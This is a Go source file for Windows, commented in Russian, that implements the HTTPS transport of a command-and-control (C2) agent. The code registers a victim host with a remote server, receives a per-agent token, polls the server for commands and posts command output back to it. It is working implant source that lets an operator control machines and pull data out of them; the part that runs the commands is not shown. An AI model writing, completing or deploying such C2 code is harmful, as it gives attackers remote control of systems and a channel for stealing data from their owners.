//go:build windows

// Package c2 — HTTPS-транспорт агента (poll/result).
package c2

import (
	"bytes"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"time"
)

// Task — задача с сервера.
type Task struct {
	ID   string          `json:"id"`
	Cmd  string          `json:"cmd"`
	Args json.RawMessage `json:"args"`
}

// Str возвращает аргумент как строку (если это строка).
func (t *Task) Str() string {
	if len(t.Args) == 0 {
		return ""
	}
	var s string
	if err := json.Unmarshal(t.Args, &s); err != nil {
		return ""
	}
	return s
}

// Result — ответ на задачу.
type Result struct {
	TaskID string `json:"task_id"`
	Output any    `json:"output,omitempty"`
	Error  string `json:"error,omitempty"`
}

type nextResp struct {
	Task *Task `json:"task"`
}

type registerResp struct {
	ID    string `json:"id"`
	Token string `json:"token"`
}

// StatusError — ответ сервера не 200.
type StatusError struct {
	Code int
	Msg  string
}

func (e *StatusError) Error() string {
	return fmt.Sprintf("http %d: %s", e.Code, e.Msg)
}

// Client — базовый HTTPS-клиент C2.
type Client struct {
	base   string
	secret string
	key    string // per-agent токен из register
	http   *http.Client
}

func New(base, secret string) *Client {
	return &Client{
		base:   base,
		secret: secret,
		http: &http.Client{
			Timeout: 30 * time.Second,
			Transport: &http.Transport{
				DialContext:         (&net.Dialer{Timeout: 10 * time.Second}).DialContext,
				MaxIdleConns:        4,
				IdleConnTimeout:     90 * time.Second,
				TLSHandshakeTimeout: 10 * time.Second,
			},
		},
	}
}

// SetKey задаёт per-agent токен (подставляется в X-Key).
func (c *Client) SetKey(key string) { c.key = key }

// Key — текущий per-agent токен.
func (c *Client) Key() string { return c.key }

func (c *Client) do(method, path string, body any, out any) error {
	var rd io.Reader
	if body != nil {
		raw, err := json.Marshal(body)
		if err != nil {
			return err
		}
		rd = bytes.NewReader(raw)
	}
	req, err := http.NewRequest(method, c.base+path, rd)
	if err != nil {
		return err
	}
	if c.key != "" {
		req.Header.Set("X-Key", c.key)
	} else {
		req.Header.Set("X-Secret", c.secret)
	}
	if body != nil {
		req.Header.Set("Content-Type", "application/json")
	}
	resp, err := c.http.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		msg, _ := io.ReadAll(io.LimitReader(resp.Body, 512))
		return &StatusError{Code: resp.StatusCode, Msg: string(bytes.TrimSpace(msg))}
	}
	if out == nil {
		_, _ = io.Copy(io.Discard, resp.Body)
		return nil
	}
	return json.NewDecoder(resp.Body).Decode(out)
}

// Register — отправка инфо, возвращает id и персональный токен.
func (c *Client) Register(info any) (id, token string, err error) {
	var out registerResp
	if err := c.PostJSON("/api/register", info, &out); err != nil {
		return "", "", err
	}
	if out.ID == "" || out.Token == "" {
		return "", "", fmt.Errorf("register: empty id/token")
	}
	return out.ID, out.Token, nil
}

func (c *Client) PostJSON(path string, body any, out any) error {
	return c.do(http.MethodPost, path, body, out)
}

func (c *Client) PostResult(agentID string, r Result) error {
	return c.do(http.MethodPost, "/api/result/"+agentID, r, nil)
}

// NextTask забирает следующую задачу или nil.
func (c *Client) NextTask(agentID string) (*Task, error) {
	var out nextResp
	if err := c.do(http.MethodGet, "/api/task/"+agentID, nil, &out); err != nil {
		return nil, err
	}
	return out.Task, nil
}
